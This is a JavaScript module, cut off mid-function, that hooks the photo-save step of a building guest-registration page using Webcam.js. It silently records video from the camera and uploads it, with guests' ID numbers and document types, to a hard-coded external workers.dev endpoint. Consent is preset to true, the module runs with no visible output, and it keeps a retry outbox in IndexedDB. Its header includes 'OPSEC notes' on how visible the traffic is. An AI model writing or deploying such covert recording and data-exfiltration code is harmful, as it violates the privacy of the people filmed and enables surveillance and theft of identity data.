/*
 * Purpose: Record the existing Webcam.js stream as video-only WebM, keep a
 *          temporary IndexedDB outbox across the original photo-save reload,
 *          and upload recordings to an explicitly authorized HTTPS endpoint.
 * Usage: Load this classic script after the original page scripts. The
 *        preconfigured DEFAULT_CONFIG block below already points at the
 *        authorized Worker endpoint with operational consent confirmed, so
 *        the module activates by itself on a recognized building page. The
 *        building is derived from the page location: a single
 *        <building>.huespedmanager.com subdomain, the first path segment on
 *        root huespedmanager.com, or the edificiopalmettoeliptic.com host.
 *        Optionally define window.PE_VIDEO_UPLOAD_CONFIG before loading to
 *        override non-building values:
 *        {
 *          fieldName: 'video',             // optional
 *          headers: { 'X-Example': 'value' }, // optional; Authorization is always stripped
 *          buildingId: 'edificio-001',     // optional; must exactly match the derived building
 *          finalizationTimeoutMs: 2000,
 *          storageTimeoutMs: 4000,
 *          maxRecordingMs: 15000,
 *          maxVideoBytes: 25000000,
 *          uploadTimeoutMs: 30000,
 *          outboxTtlMs: 86400000
 *        };
 * Expected output: No visual or console output. Guardar retains its original
 *                  behavior; successful uploads remove their own outbox item.
 * OPSEC notes: One standard HTTPS POST per upload attempt is visible to normal
 *              browser, server, proxy, and monitoring logs. Noise is moderate
 *              on poor networks because init/online can retry retained items.
 *              Artifacts are limited to the per-building
 *              pe_video_upload_outbox_v1_<buildingId> IndexedDB database; failed items remain there for retry. This module does
 *              not disable logs, conceal activity, persist elsewhere, or use
 *              anti-analysis techniques. No real credentials are included.
 * Integration source: adapted to the existing Webcam.js flow in
 *              sistema/webcam_fotos/index.php (Webcam.set/attach and save_photo).
 */
(function () {
  'use strict';

  var INSTANCE_KEY = 'PE_VIDEO_UPLOAD_V1_INSTANCE';
  var DATABASE_BASE_NAME = 'pe_video_upload_outbox_v1';
  var DATABASE_VERSION = 1;
  var STORE_NAME = 'uploads';
  var MIME_CANDIDATES = [
    'video/webm;codecs=vp9',
    'video/webm;codecs=vp8',
    'video/webm',
  ];

  // Preconfigured one-tag operation: the authorized Worker endpoint and
  // operational consent are already set. Recording still requires a
  // derivable (or exactly matching) building slug and an HTTPS endpoint;
  // an explicit consentConfirmed: false disables the module.
  /* BEGIN DEFAULT_CONFIG */
  var DEFAULT_CONFIG = {
    endpoint: 'https://huespedmanager-video-upload.rdb-c64.workers.dev',
    consentConfirmed: true,
    fieldName: 'video',
    headers: {},
    finalizationTimeoutMs: 2000,
    storageTimeoutMs: 4000,
    maxRecordingMs: 15000,
    maxVideoBytes: 25000000,
    uploadTimeoutMs: 30000,
    outboxTtlMs: 86400000,
  };
  /* END DEFAULT_CONFIG */

  if (!window || window[INSTANCE_KEY]) return;

  function mergeHeaders(defaultHeaders, suppliedHeaders) {
    var result = {};
    [defaultHeaders, suppliedHeaders].forEach(function (headers) {
      if (!headers || typeof headers !== 'object' || Array.isArray(headers)) return;
      Object.keys(headers).forEach(function (key) {
        if (key === '__proto__') return;
        result[key] = headers[key];
      });
    });
    return result;
  }

  function normalizeTimeout(value, fallback) {
    return typeof value === 'number' && isFinite(value) && value > 0
      ? Math.max(1, value)
      : fallback;
  }

  // Strict building derivation from the page location. Rules mirror the
  // Worker's resolver: a lowercase [a-z0-9-] slug of at most 63 characters
  // without double dashes or reserved labels, HTTPS only, and no non-default
  // port (location.port is empty for the default HTTPS port, so an explicit
  // HTTPS :443 is normalized/accepted; any other port disables the module).
  var BUILDING_SLUG_PATTERN = /^[a-z0-9](?:[a-z0-9-]{0,61}[a-z0-9])?$/;
  var RESERVED_BUILDING_SLUGS = {
    www: true,
    sistema: true,
    js: true,
    css: true,
    images: true,
  };
  var ROOT_HOST = 'huespedmanager.com';
  var ROOT_SUFFIX = '.huespedmanager.com';
  var PALMETTO_HOST = 'edificiopalmettoeliptic.com';
  var PALMETTO_SLUG = 'palmettoeliptic';

  function isValidBuildingSlug(value) {
    return (
      typeof value === 'string' &&
      BUILDING_SLUG_PATTERN.test(value) &&
      value.indexOf('--') === -1 &&
      !Object.prototype.hasOwnProperty.call(RESERVED_BUILDING_SLUGS, value)
    );
  }

  function firstPathSegment(pathname) {
    if (typeof pathname !== 'string') return '';
    var parts = pathname.split('/');
    // A leading slash makes parts[0] empty; the first segment is parts[1].
    return parts.length > 1 ? parts[1] : '';
  }

  function deriveBuildingId(location) {
    if (!location || location.protocol !== 'https:' || location.port) return '';
    var hostname =
      typeof location.hostname === 'string' ? location.hostname.toLowerCase() : '';
    if (!hostname) return '';
    // The dedicated Palmetto custom domain maps to its building directly.
    if (hostname === PALMETTO_HOST) return PALMETTO_SLUG;
    // Root host: the Murano-style building is the first path segment.
    if (hostname === ROOT_HOST) {
      // Path segments are case-sensitive: validate the original segment
      // without normalization so /Muranoelite/... never repairs into a slug.
      var segment = firstPathSegment(location.pathname);
      return isValidBuildingSlug(segment) ? segment : '';
    }
    // Murano-style single subdomain of huespedmanager.com.
    var suffixIndex = hostname.length - ROOT_SUFFIX.length;
    if (suffixIndex > 0 && hostname.slice(suffixIndex) === ROOT_SUFFIX) {
      var slug = hostname.slice(0, suffixIndex);
      // Nested subdomains are never a valid building label.
      if (slug.indexOf('.') !== -1) return '';
      return isValidBuildingSlug(slug) ? slug : '';
    }
    return '';
  }

  function buildUploadHeaders(defaultHeaders, suppliedHeaders, buildingId) {
    var result = mergeHeaders(defaultHeaders, suppliedHeaders);
    // Legacy credentials and residual building tags must never leave the
    // browser: drop every case-insensitive authorization and
    // x-pe-building-id variant before assigning the canonical derived
    // header, so HTTP header merging can never produce duplicate values.
    Object.keys(result).forEach(function (key) {
      var lowerKey = key.toLowerCase();
      if (lowerKey === 'authorization' || lowerKey === 'x-pe-building-id') {
        delete result[key];
      }
    });
    result['X-PE-Building-ID'] = buildingId;
    return result;
  }

  function normalizeConfiguration(value, derivedBuildingId) {
    var supplied = value && typeof value === 'object' ? value : {};
    var endpoint =
      supplied.endpoint !== undefined ? supplied.endpoint : DEFAULT_CONFIG.endpoint;
    var fieldName =
      supplied.fieldName !== undefined ? supplied.fieldName : DEFAULT_CONFIG.fieldName;
    var consent =
      supplied.consentConfirmed !== undefined
        ? supplied.consentConfirmed
        : DEFAULT_CONFIG.consentConfirmed;
    // An explicit buildingId is accepted only when it exactly equals the
    // derived value; mismatches are never sanitized into acceptance.
    var buildingId;
    if (supplied.buildingId !== undefined) {
      buildingId = supplied.buildingId === derivedBuildingId ? derivedBuildingId : '';
    } else {
      buildingId = derivedBuildingId;
    }

    return {
      endpoint: typeof endpoint === 'string' ? endpoint.trim() : '',
      consentConfirmed: consent === true,
      buildingId: buildingId,
      fieldName:
        typeof fieldName === 'string' && fieldName.trim() ? fieldName.trim() : 'video',
      headers: buildUploadHeaders(DEFAULT_CONFIG.headers, supplied.headers, buildingId),
      finalizationTimeoutMs: normalizeTimeout(
        supplied.finalizationTimeoutMs !== undefined
          ? supplied.finalizationTimeoutMs
          : DEFAULT_CONFIG.finalizationTimeoutMs,
        2000,
      ),
      storageTimeoutMs: normalizeTimeout(
        supplied.storageTimeoutMs !== undefined
          ? supplied.storageTimeoutMs
          : DEFAULT_CONFIG.storageTimeoutMs,
        4000,
      ),
      maxRecordingMs: normalizeTimeout(
        supplied.maxRecordingMs !== undefined
          ? supplied.maxRecordingMs
          : DEFAULT_CONFIG.maxRecordingMs,
        15000,
      ),
      maxVideoBytes: normalizeTimeout(
        supplied.maxVideoBytes !== undefined
          ? supplied.maxVideoBytes
          : DEFAULT_CONFIG.maxVideoBytes,
        25000000,
      ),
      uploadTimeoutMs: normalizeTimeout(
        supplied.uploadTimeoutMs !== undefined
          ? supplied.uploadTimeoutMs
          : DEFAULT_CONFIG.uploadTimeoutMs,
        30000,
      ),
      outboxTtlMs: normalizeTimeout(
        supplied.outboxTtlMs !== undefined
          ? supplied.outboxTtlMs
          : DEFAULT_CONFIG.outboxTtlMs,
        86400000,
      ),
    };
  }

  function isHttpsEndpoint(endpoint) {
    if (!endpoint || typeof window.URL !== 'function') return false;
    try {
      return new window.URL(endpoint).protocol === 'https:';
    } catch (error) {
      return false;
    }
  }

  var config = normalizeConfiguration(
    window.PE_VIDEO_UPLOAD_CONFIG,
    deriveBuildingId(window.location),
  );
  // A derived (or exactly matching) building slug is required: without it
  // the module stays disabled.
  if (config.consentConfirmed !== true || !isHttpsEndpoint(config.endpoint) || !config.buildingId) {
    return;
  }

  // Each building gets its own outbox namespace so one building's pending
  // records are never enumerated, uploaded, or deleted by another building.
  var DATABASE_NAME = DATABASE_BASE_NAME + '_' + config.buildingId;

  // Set the explicit idempotence guard before registering any browser callbacks.
  window[INSTANCE_KEY] = { version: 1 };

  var databasePromise = null;
  var uploadsInFlight = Object.create(null);
  var uploadsQueued = Object.create(null);
  var uploadQueue = Promise.resolve();
  var recordingSession = null;
  var streamPreparations = new WeakMap();
  var saveInProgress = false;
  var resumeRunning = false;
  var resumeQueued = false;
  var MAX_UPLOAD_ATTEMPTS = 5;
  var originalSavePhoto = typeof window.save_photo === 'function' ? window.save_photo : null;

  function ignoreFailure() {
    return null;
  }

  // Resolve with null on rejection/timeout. Late promise settlements are ignored,
  // so a stalled recorder or IndexedDB request can never continue a save twice.
  function settleWithin(promise, timeoutMs) {
    return new Promise(function (resolve) {
      var completed = false;
      var timer = null;

      function finish(value) {
        if (completed) return;
        completed = true;
        if (timer !== null && typeof window.clearTimeout === 'function') {
          window.clearTimeout(timer);
          timer = null;
        }
        resolve(value || null);
      }

      try {
        if (typeof window.setTimeout !== 'function') {
          finish(null);
          return;
        }
        timer = window.setTimeout(function () {
          finish(null);
        }, timeoutMs);
        Promise.resolve(promise).then(finish, function () {
          finish(null);
        });
      } catch (error) {
        finish(null);
      }
    });
  }

  function selectWebmMimeType() {
    var MediaRecorderConstructor = window.MediaRecorder;
    if (
      typeof MediaRecorderConstructor !== 'function' ||
      typeof MediaRecorderConstructor.isTypeSupported !== 'function'
    ) {
      return '';
    }
    for (var index = 0; index < MIME_CANDIDATES.length; index += 1) {
      try {
        if (MediaRecorderConstructor.isTypeSupported(MIME_CANDIDATES[index])) {
          return MIME_CANDIDATES[index];
        }
      } catch (error) {
        return '';
      }
    }
    return '';
  }

  var selectedMimeType = selectWebmMimeType();

  function openOutbox() {
    if (databasePromise) return databasePromise;
    if (!window.indexedDB || typeof window.indexedDB.open !== 'function') {
      return Promise.reject(new Error('IndexedDB is unavailable'));
    }

    var attempt = new Promise(function (resolve, reject) {
      var settled = false;
      var request;

      function resolveOnce(database) {
        if (settled) {
          // An onsuccess arriving after onblocked must not become the cached
          // connection; close the late database instead.
          try {
            if (database && typeof database.close === 'function') database.close();
          } catch (error) {
            // The late connection is already detached from the cache.
          }
          return;
        }
        settled = true;
        resolve(database);
      }

      function rejectOnce(error) {
        if (settled) return;
        settled = true;
        reject(error);
      }

      try {
        request = window.indexedDB.open(DATABASE_NAME, DATABASE_VERSION);
      } catch (error) {
        rejectOnce(error);
        return;
      }

      request.onupgradeneeded = function (event) {
        try {
          var database = event.target.result;
          if (!database.objectStoreNames.contains(STORE_NAME)) {
            database.createObjectStore(STORE_NAME, { keyPath: 'upload_id' });
          }
        } catch (error) {
          rejectOnce(error);
        }
      };
      request.onsuccess = function (event) {
        resolveOnce(event.target.result);
      };
      request.onerror = function () {
        rejectOnce(request.error || new Error('Unable to open the video outbox'));
      };
      request.onblocked = function () {
        rejectOnce(new Error('Video outbox opening was blocked'));
      };
    });

    databasePromise = attempt;
    // Clear only this rejected attempt so a later save opens a fresh connection;
    // a newer attempt cached in the meantime is left untouched. The cleanup
    // callback never throws, so no unhandled rejection escapes.
    attempt.catch(function () {
      if (databasePromise === attempt) databasePromise = null;
    });
    return attempt;
  }

  function putRecord(record) {
    return openOutbox().then(function (database) {
      return new Promise(function (resolve, reject) {
        var transaction;
        try {
          transaction = database.transaction(STORE_NAME, 'readwrite');
          transaction.oncomplete = function () {
            resolve(record);
          };
          transaction.onerror = function () {
            reject(transaction.error || new Error('Unable to store the video'));
          };
          transaction.onabort = function () {
            reject(transaction.error || new Error('Video storage was aborted'));
          };
          transaction.objectStore(STORE_NAME).put(record);
        } catch (error) {
          reject(error);
        }
      });
    });
  }

  function getAllRecords() {
    return openOutbox().then(function (database) {
      return new Promise(function (resolve, reject) {
        var transaction;
        var request;
        try {
          transaction = database.transaction(STORE_NAME, 'readonly');
          transaction.onerror = function () {
            reject(transaction.error || new Error('Unable to read the video outbox'));
          };
          var store = transaction.objectStore(STORE_NAME);

          if (typeof store.getAll === 'function') {
            request = store.getAll();
            request.onsuccess = function (event) {
              resolve(event.target.result || []);
            };
          } else {
            var records = [];
            request = store.openCursor();
            request.onsuccess = function (event) {
              var cursor = event.target.result;
              if (!cursor) {
                resolve(records);
                return;
              }
              records.push(cursor.value);
              cursor.continue();
            };
          }
          request.onerror = function () {
            reject(request.error || new Error('Unable to enumerate the video outbox'));
          };
        } catch (error) {
          reject(error);
        }
      });
    });
  }

  function deleteRecord(uploadId) {
    return openOutbox().then(function (database) {
      return new Promise(function (resolve, reject) {
        var transaction;
        try {
          transaction = database.transaction(STORE_NAME, 'readwrite');
          transaction.oncomplete = function () {
            resolve(true);
          };
          transaction.onerror = function () {
            reject(transaction.error || new Error('Unable to remove the uploaded video'));
          };
          transaction.onabort = function () {
            reject(transaction.error || new Error('Uploaded-video removal was aborted'));
          };
          transaction.objectStore(STORE_NAME).delete(uploadId);
        } catch (error) {
          reject(error);
        }
      });
    });
  }

  function createUploadForm(record) {
    var form = new window.FormData();
    form.append(config.fieldName, record.blob, record.filename);
    form.append('document_type', record.document_type);
    form.append('document_number', record.document_number);
    form.append('recorded_at', record.recorded_at);
    form.append('upload_id', record.upload_id);
    // Legacy records predate the building tag; they belong to this namespace.
    form.append('building_id', record.building_id || config.buildingId);
    return form;
  }

  // Persist one failed-attempt marker so retry bounds survive reloads. The
  // upsert is best-effort; a storage failure must not escape the drain.
  function recordUploadFailure(record) {
    record.attempts = (record.attempts || 0) + 1;
    return putRecord(record).then(ignoreFailure, ignoreFailure);
  }

  // Parse the Worker acknowledgment without throwing on invalid or absent JSON.
  function readJsonBody(response) {
    try {
      if (!response || typeof response.json !== 'function') return Promise.resolve(null);
      return Promise.resolve(response.json()).then(
        function (body) {
          return body || null;
        },
        function () {
          return null;
        },
      );
    } catch (error) {
      return Promise.resolve(null);
    }
  }

  // One bounded upload attempt shared by the save path and the outbox drain.
  // uploadsInFlight deduplicates concurrent references to the same record.
  function uploadWithTimeout(record) {
    if (!record || !record.upload_id || !record.blob) return Promise.resolve(false);
    var uploadId = record.upload_id;
    if (uploadsInFlight[uploadId]) return uploadsInFlight[uploadId];

    var trackedPromise = runUploadAttempt(record, uploadId);
    trackedPromise = trackedPromise.then(
      function (result) {
        if (uploadsInFlight[uploadId] === trackedPromise) {
          delete uploadsInFlight[uploadId];
        }
        return result;
      },
      function () {
        if (uploadsInFlight[uploadId] === trackedPromise) {
          delete uploadsInFlight[uploadId];
        }
        return false;
      },
    );

    uploadsInFlight[uploadId] = trackedPromise;
    return trackedPromise;
  }

  // Single terminal path for every post-validation failure (missing fetch,
  // FormData/AbortController construction throw, synchronous fetch throw,
  // network rejection, non-ack response, settlement timeout): persists
  // exactly one bounded attempt marker and resolves false.
  function finishFailedUpload(record) {
    return settleWithin(recordUploadFailure(record), config.storageTimeoutMs).then(
      function () {
        return false;
      },
    );
  }

  function runUploadAttempt(record, uploadId) {
    var controller = null;
    var requestPromise;
    try {
      if (typeof window.fetch !== 'function') return finishFailedUpload(record);
      var fetchOptions = {
        method: 'POST',
        headers: config.headers,
        body: createUploadForm(record),
        credentials: 'omit',
      };
      // fetch is invoked synchronously; callers deliberately do not await its response.
      if (typeof window.AbortController === 'function') {
        controller = new window.AbortController();
        fetchOptions.signal = controller.signal;
      }
      requestPromise = window.fetch(config.endpoint, fetchOptions);
    } catch (error) {
      return finishFailedUpload(record);
    }

    var settled = false;
    var timeoutTimer = null;
    return new Promise(function (resolve) {
      function finish(success) {
        if (settled) return;
        settled = true;
        if (timeoutTimer !== null && typeof window.clearTimeout === 'function') {
          window.clearTimeout(timeoutTimer);
          timeoutTimer = null;
        }
        resolve(success);
      }
      // Bound settlement even when AbortController is unavailable; the abort
      // itself is only issued when a controller exists.
      if (typeof window.setTimeout === 'function') {
        timeoutTimer = window.setTimeout(function () {
          timeoutTimer = null;
          if (controller) {
            try {
              controller.abort();
            } catch (error) {
              // The controller is already detached from its request.
            }
          }
          finish(false);
        }, config.uploadTimeoutMs);
      }
      Promise.resolve(requestPromise).then(
        function (response) {
          if (settled) return;
          // Deletion requires the strict Worker acknowledgment: HTTP 2xx and a
          // JSON body { ok: true, upload_id } echoing this record exactly.
          if (!response || response.ok !== true) {
            finish(false);
            return;
          }
          readJsonBody(response).then(function (body) {
            finish(body !== null && body.ok === true && body.upload_id === uploadId);
          });
        },
        function () {
          finish(false);
        },
      );
    }).then(function (acknowledged) {
      if (acknowledged) {
        // The Worker confirmed receipt; only the bounded outbox delete may fail.
        return settleWithin(deleteRecord(uploadId), config.storageTimeoutMs).then(function (
          deleted,
        ) {
          return deleted === true;
        });
      }
      return finishFailedUpload(record);
    });
  }

  function getRecordFresh(uploadId) {
    return openOutbox().then(function (database) {
      return new Promise(function (resolve, reject) {
        var transaction;
        var request;
        try {
          transaction = database.transaction(STORE_NAME, 'readonly');
          transaction.onerror = function () {
            reject(transaction.error || new Error('Unable to read the queued video'));
          };
          request = transaction.objectStore(STORE_NAME).get(uploadId);
          request.onsuccess = function (event) {
            resolve(event.target.result || null);
          };
          request.onerror = function () {
            reject(request.error || new Error('Unable to read the queued video'));
          };
        } catch (error) {
          reject(error);
        }
      });
    });
  }

  // One global sequential queue: every upload (save path or outbox drain)
  // runs one at a time; a queued task starts only after the previous upload
  // settles. uploadsQueued deduplicates by upload_id across queued and
  // running tasks so a stale closure can never re-fetch the same record.
  // Callers receive the run promise but the original local save is never held
  // waiting for the network.
  function enqueueUpload(uploadId, task) {
    var existing = uploadsQueued[uploadId];
    if (existing) return existing;
    var run = uploadQueue.then(function () {
      return task();
    });
    uploadQueue = run.then(ignoreFailure, ignoreFailure);
    var tracked = run.then(
      function (result) {
        if (uploadsQueued[uploadId] === tracked) {
          delete uploadsQueued[uploadId];
        }
        return result;
      },
      function () {
        if (uploadsQueued[uploadId] === tracked) {
          delete uploadsQueued[uploadId];
        }
        return false;
      },
    );
    uploadsQueued[uploadId] = tracked;
    return tracked;
  }

  // Queue one record for upload. Immediately before fetching, re-check the
  // attempt bound; drain-queued records additionally re-read the outbox so a
  // record completed or exhausted after enumeration is never uploaded again.
  // The save path skips the existence check because its own put may have
  // failed and the direct upload must still run.
  function enqueueRecordUpload(record, requireExisting) {
    if (!record || !record.upload_id) return Promise.resolve(false);
    return enqueueUpload(record.upload_id, function () {
      if (!requireExisting) {
        if ((record.attempts || 0) >= MAX_UPLOAD_ATTEMPTS) return false;
        return uploadWithTimeout(record);
      }
      return settleWithin(
        getRecordFresh(record.upload_id),
        config.storageTimeoutMs,
      ).then(function (fresh) {
        // Null means deleted, unreadable, or a stalled read: never upload
        // stale or timed-out data. The retained record is retried by a later
        // resume; the queue and drain guards are already released here.
        if (!fresh || !fresh.blob) return true;
        if ((fresh.attempts || 0) >= MAX_UPLOAD_ATTEMPTS) return false;
        return uploadWithTimeout(fresh);
      });
    });
  }

  function recordCreatedMs(record) {
    var stamp = record && (record.created_at || record.recorded_at);
    if (!stamp) return NaN;
    return new Date(stamp).getTime();
  }

  function isExpired(record, nowMs) {
    var createdMs = recordCreatedMs(record);
    if (!isFinite(createdMs)) return false;
    return nowMs - createdMs > config.outboxTtlMs;
  }

  // Records explicitly tagged with another building belong to a different
  // namespace: they are never uploaded or attempt-marked here, and unexpired
  // entries are retained untouched. The global outbox TTL privacy rule still
  // applies to every local record, so expired foreign entries are deleted by
  // the same bounded expiry cleanup as own-building records. Untagged legacy
  // records predate building isolation and belong to this namespace.
  function isForeignBuilding(record) {
    return (
      typeof record.building_id === 'string' &&
      record.building_id !== '' &&
      record.building_id !== config.buildingId
    );
  }

  // Single sequential drain for the init and online paths. Enumeration is
  // bounded by storageTimeoutMs so a stalled outbox open can never hold the
  // guard forever; concurrent resume requests collapse into one queued retry
  // that runs when the current drain finishes (no timers, no duplicates).
  function resumePendingUploads() {
    if (resumeRunning) {
      resumeQueued = true;
      return Promise.resolve(false);
    }
    resumeRunning = true;
    function finishResume() {
      resumeRunning = false;
      if (resumeQueued) {
        resumeQueued = false;
        resumePendingUploads();
      }
      return false;
    }
    return settleWithin(getAllRecords(), config.storageTimeoutMs)
      .then(function (records) {
        var nowMs = new Date().getTime();
        var sequence = Promise.resolve(true);
        (records || []).forEach(function (record) {
          sequence = sequence.then(function () {
            // The TTL privacy rule applies to every local record, including
            // foreign-tagged ones; expiry deletion runs before the foreign
            // check so expired entries are always removed locally.
            if (isExpired(record, nowMs)) {
              return settleWithin(
                deleteRecord(record.upload_id),
                config.storageTimeoutMs,
              ).then(ignoreFailure, ignoreFailure);
            }
            if (isForeignBuilding(record)) return false;
            if ((record.attempts || 0) >= MAX_UPLOAD_ATTEMPTS) return false;
            return enqueueRecordUpload(record, true);
          });
        });
        return sequence;
      })
      .then(finishResume, finishResume);
  }

  function buildSessionBlob(session) {
    if (!session || session.failed || !session.chunks.length) return null;
    try {
      var blob = new window.Blob(session.chunks, {
        type: session.recorder.mimeType || selectedMimeType,
      });
      // A finalized but empty recording carries no usable frames; discard it.
      return blob.size === 0 ? null : blob;
    } catch (error) {
      return null;
    }
  }

  function finishSessionFinalization(session, blob) {
    if (!session.active || typeof session.finishFinalization !== 'function') return;
    var finish = session.finishFinalization;
    session.finishFinalization = null;
    finish(blob || null);
  }

  function clearDurationTimer(session) {
    if (!session) return;
    if (session.durationTimer !== null && typeof window.clearTimeout === 'function') {
      window.clearTimeout(session.durationTimer);
    }
    session.durationTimer = null;
  }

  function startRecordingWithStream(stream) {
    if (!selectedMimeType || recordingSession || !stream) return;

    var session = {
      recorder: null,
      chunks: [],
      totalBytes: 0,
      failed: false,
      active: true,
      durationTimer: null,
      finalizationPromise: null,
      finishFinalization: null,
    };
    var candidate;
    try {
      // Reuse the same camera stream after its one-time track preparation;
      // the module never calls getUserMedia or changes Webcam's photo settings.
      candidate = new window.MediaRecorder(stream, { mimeType: selectedMimeType });
      session.recorder = candidate;
      recordingSession = session;

      candidate.ondataavailable = function (event) {
        if (!session.active || session.failed || !event || !event.data) return;
        var size = typeof event.data.size === 'number' ? event.data.size : 0;
        // Ignore empty chunks: they carry no frames and must not inflate the
        // byte counter or produce an empty final Blob.
        if (size === 0) return;
        session.totalBytes += size;
        if (session.totalBytes > config.maxVideoBytes) {
          // Only the video is discarded; the original photo save still runs.
          session.failed = true;
          session.chunks = [];
          clearDurationTimer(session);
          try {
            candidate.stop();
          } catch (error) {
            finishSessionFinalization(session, null);
          }
          return;
        }
        session.chunks.push(event.data);
      };
      candidate.onerror = function () {
        if (!session.active) return;
        session.failed = true;
        clearDurationTimer(session);
        finishSessionFinalization(session, null);
      };
      candidate.onstop = function () {
        if (!session.active) return;
        finishSessionFinalization(session, buildSessionBlob(session));
      };
      candidate.start(1000);
      if (typeof window.setTimeout === 'function') {
        // One duration cap per session: stop normally so the finalized Blob is
        // retained in this session until Guardar; never auto-upload here.
        session.durationTimer = window.setTimeout(function () {
          session.durationTimer = null;
          if (!session.active || session.failed) return;
          try {
            candidate.stop();
          } catch (error) {
            session.failed = true;
            finishSessionFinalization(session, null);
          }
        }, config.maxRecordingMs);
      }
    } catch (error) {
      session.active = false;
      session.failed = true;
      session.finishFinalization = null;
      clearDurationTimer(session);
      if (candidate) {
        try {
          candidate.ondataavailable = null;
          candidate.onerror = null;
          candidate.onstop = null;
        } catch (handlerError) {
          // The failed session is already detached from future save operations.
        }
      }
      if (recordingSession === session) recordingSession = null;
    }
  }

  function finitePositive(value) {
    return typeof value === 'number' && isFinite(value) && value > 0;
  }

  function nativeFourThreeTarget(capabilities) {
    var maxWidth = capabilities && capabilities.width && capabilities.width.max;
    var maxHeight = capabilities && capabilities.height && capabilities.height.max;
    if (!finitePositive(maxWidth) || !finitePositive(maxHeight)) return null;
    // Bound both dimensions by the advertised native maxima while retaining
    // the photo flow's 4:3 shape. For a 1920x1080 capability range this yields
    // a 1440x1080 target rather than a 16:9 request.
    var width = Math.min(maxWidth, maxHeight * 4 / 3);
    return {
      width: Math.round(width),
      height: Math.round(width * 3 / 4),
    };
  }

  function isFourThreeSettings(settings) {
    if (!settings || !finitePositive(settings.width) || !finitePositive(settings.height)) return false;
    return Math.abs(settings.width / settings.height - 4 / 3) <= 0.01;
  }

  function restoreTrackSettings(track, settings) {
    if (!settings) return Promise.resolve(null);
    var previous = {};
    if (finitePositive(settings.width)) previous.width = { exact: settings.width };
    if (finitePositive(settings.height)) previous.height = { exact: settings.height };
    var aspectRatio = finitePositive(settings.aspectRatio)
      ? settings.aspectRatio
      : (isFourThreeSettings(settings) ? settings.width / settings.height : null);
    if (finitePositive(aspectRatio)) previous.aspectRatio = { exact: aspectRatio };
    if (finitePositive(settings.frameRate)) previous.frameRate = { exact: settings.frameRate };
    try {
      return Promise.resolve(track.applyConstraints(previous)).catch(function () { return null; });
    } catch (error) {
      return Promise.resolve(null);
    }
  }

  function prepareTrack(track) {
    var capabilities;
    var previous;
    try {
      capabilities = track.getCapabilities();
      previous = track.getSettings();
    } catch (error) {
      return Promise.resolve(null);
    }
    var target = nativeFourThreeTarget(capabilities);
    if (!target) return Promise.resolve(null);
    var requested = {
      width: { ideal: target.width },
      height: { ideal: target.height },
      aspectRatio: { exact: 4 / 3 },
      frameRate: { ideal: 30 },
    };
    var applied;
    try {
      applied = track.applyConstraints(requested);
    } catch (error) {
      return Promise.resolve(null);
    }
    return Promise.resolve(applied).then(function () {
      var actual;
      try {
        actual = track.getSettings();
      } catch (error) {
        // The track may already have changed: a settings-read failure must
        // still trigger the same best-effort restoration as a non-4:3 result.
        return restoreTrackSettings(track, previous);
      }
      if (isFourThreeSettings(actual)) return null;
      // Attempt to restore the known-working photo track before recording.
      // A rejected restoration is swallowed so local photo/save behavior can
      // continue; real-hardware verification remains required for this path.
      return restoreTrackSettings(track, previous);
    }).catch(function () { return null; });
  }

  function preparationForStream(stream) {
    var cached = streamPreparations.get(stream);
    if (cached) return cached;
    var track;
    try {
      if (typeof stream.getVideoTracks !== 'function') return null;
      var tracks = stream.getVideoTracks();
      track = tracks && tracks[0];
    } catch (error) {
      return null;
    }
    if (!track || typeof track.getCapabilities !== 'function' ||
        typeof track.getSettings !== 'function' || typeof track.applyConstraints !== 'function') {
      return null;
    }
    var preparation = { pending: true, queued: false, promise: null };
    streamPreparations.set(stream, preparation);
    preparation.promise = prepareTrack(track).then(function () {
      preparation.pending = false;
    }, function () {
      preparation.pending = false;
    });
    return preparation;
  }

  function startRecording() {
    if (!selectedMimeType || recordingSession) return;
    var webcam = window.Webcam;
    var stream = webcam && webcam.stream;
    if (!stream) return;
    var preparation = preparationForStream(stream);
    if (!preparation) {
      startRecordingWithStream(stream);
      return;
    }
    if (preparation.pending) {
      if (!preparation.queued) {
        preparation.queued = true;
        preparation.promise.then(function () {
          preparation.queued = false;
          startRecording();
        });
      }
      return;
    }
    startRecordingWithStream(stream);
  }

  function finalizeRecording(session) {
    if (!session || !session.active || !session.recorder) return Promise.resolve(null);
    if (session.finalizationPromise) return session.finalizationPromise;

    // A manual Guardar supersedes the duration cap: clear its timer first so
    // a delayed cap stop can never discard this recording mid-finalization.
    clearDurationTimer(session);
    session.finalizationPromise = new Promise(function (resolve) {
      var completed = false;
      session.finishFinalization = function (blob) {
        if (completed || !session.active) return;
        completed = true;
        session.finishFinalization = null;
        resolve(blob || null);
      };

      try {
        if (session.recorder.state === 'inactive') {
          finishSessionFinalization(session, buildSessionBlob(session));
        } else {
          session.recorder.stop();
        }
      } catch (error) {
        finishSessionFinalization(session, null);
      }
    });

    return session.finalizationPromise;
  }

  function resetRecordingAfterSave(session) {
    var canRestart = true;
    if (session) {
      session.active = false;
      session.finishFinalization = null;
      clearDurationTimer(session);
      if (session.recorder) {
        try {
          // MediaRecorder.stop() normally becomes inactive immediately. If a
          // broken implementation leaves it active, do not record it twice.
          canRestart = session.recorder.state === 'inactive';
          session.recorder.ondataavailable = null;
          session.recorder.onerror = null;
          session.recorder.onstop = null;
        } catch (error) {
          canRestart = false;
        }
      }
      if (recordingSession === session) recordingSession = null;
    }

    saveInProgress = false;
    // The original save returns immediately after starting its AJAX request.
    // Restart only after delegation so a failed local save can be retried; a
    // successful location.reload simply discards this short-lived new session.
    if (canRestart) startRecording();
  }

  function sanitizeFileComponent(value, fallback) {
    var normalized = String(value === null || value === undefined ? '' : value);
    if (typeof normalized.normalize === 'function') {
      normalized = normalized.normalize('NFKD').replace(/[\u0300-\u036f]/g, '');
    }
    normalized = normalized
      .toLowerCase()
      .replace(/[^a-z0-9]+/g, '-')
      .replace(/^-+|-+$/g, '');
    return normalized || fallback;
  }

  function readDocumentNumber() {
    try {
      var input = window.document.getElementById('send_id');
      return input && input.value !== null && input.value !== undefined
        ? String(input.value).trim()
        : '';
    } catch (error) {
      return '';
    }
  }

  function documentTypeFrom(relatedWindow, documentNumber) {
    if (!relatedWindow || relatedWindow === window) return '';
    try {
      if (
        relatedWindow.location &&
        window.location &&
        relatedWindow.location.origin !== window.location.origin
      ) {
        return '';
      }
      var relatedDocument = relatedWindow.document;
      if (!relatedDocument || typeof relatedDocument.querySelectorAll !== 'function') return '';
      var numberInputs = relatedDocument.querySelectorAll('input[name="numid[]"]');
      var typeSelects = relatedDocument.querySelectorAll('select[name="tipoid[]"]');
      for (var index = 0; index < numberInputs.length; index += 1) {
        var numberInput = numberInputs[index];
        var candidateNumber =
